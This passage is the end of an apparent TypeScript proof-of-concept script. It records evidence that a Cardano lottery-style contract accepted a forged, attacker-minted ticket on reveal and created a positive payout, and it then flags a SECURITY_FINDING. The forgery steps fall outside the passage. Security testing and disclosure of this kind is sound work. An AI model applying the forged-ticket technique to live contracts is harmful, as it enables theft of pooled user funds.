      physicalPoolValuePreserved: sameAssetsForAudit(initialPoolUtxo.assets, poolUtxo.assets),
      beaconStateSetToReadyAtIssue: true,
      syncBeaconExecuted: false,
      beaconRegistryReferenceProvidedToReveal: false,
    },
    transactionRef: txHash,
    txCbor,
    action: {
      actionClass: 'REVEAL',
      ticketNonce: ticketNonce.toString(),
      priceUsdm: PRICE_USDM.toString(),
      payout: payout.toString(),
      row1Tier,
      row2Tier,
      prizeTier,
      resultHex: toHex(expectedResult),
    },
    preState: {
      prizeRef: ref(prizeUtxo),
      poolRef: ref(poolUtxo),
      fingerprint: preStateFingerprint,
    },
    postState: {
      prizeRef: ref(postPrize),
      poolRef: ref(postPool),
      fingerprint: postStateFingerprint,
    },
    consumedUtxos: [ref(prizeUtxo), ref(poolUtxo)],
    producedUtxos: [ref(postPrize), ref(postPool)],
    callerTicketReference: ref(callerTicketUtxo),
    callerStillOwnsTicketAfterReveal: callerStillOwnsTicket,
    executableLiquidityCorrelation: {
      observationReference: executableLiquidityObservation.observationReference,
      poolInputReference: poolRef,
      observedPoolUsdmValue: fixturePoolUsdmValue.toString(),
      sourceSetExact: true,
      valuationMode: 'fixture-1-to-1-test-asset',
      canonicalEconomicPoolUsdmValueEvaluated: false,
    },
    forgedTicketRevealGate: {
      expected: 'REJECTED_BY_CANONICAL_TICKET_AND_BEACON_AUTHORITY',
      observed: 'FORGED_TICKET_REVEAL_ACCEPTED',
      payoutPositive: payout > 0n,
      pendingLiabilityCreated: payout > 0n,
      payoutSubunits: payout.toString(),
      row1Tier,
      row2Tier,
      prizeTier,
    },
    observedCardanoTransitionEvidence: evidence,
    replay: {
      rejected: replayRejected,
      error: replayError,
    },
    yaciTransactionUtxos: txUtxos,
  }, null, 2),
)

console.log(JSON.stringify({
  issueTransactionRef: issueHash,
  issuePoolReference: ref(initialPoolUtxo),
  issueTicketPolicyId: attackerTicketPolicyId,
  issuePoolPolicyId: testPolicyId,
  revealTransactionRef: txHash,
  bootstrapHash,
  consumedUtxos: [ref(prizeUtxo), ref(poolUtxo)],
  producedUtxos: [ref(postPrize), ref(postPool)],
  payout: payout.toString(),
  replayRejected,
  payoutPositive: payout > 0n,
}, null, 2))

if (payout > 0n) {
  console.error('SECURITY_FINDING: B1 accepted a caller-policy ticket with caller-authored BeaconReady datum and Reveal crystallized a positive pending liability without canonical MintPolicy, Counter, Treasury, or SyncBeacon/Registry reference')
  process.exitCode = 4
}
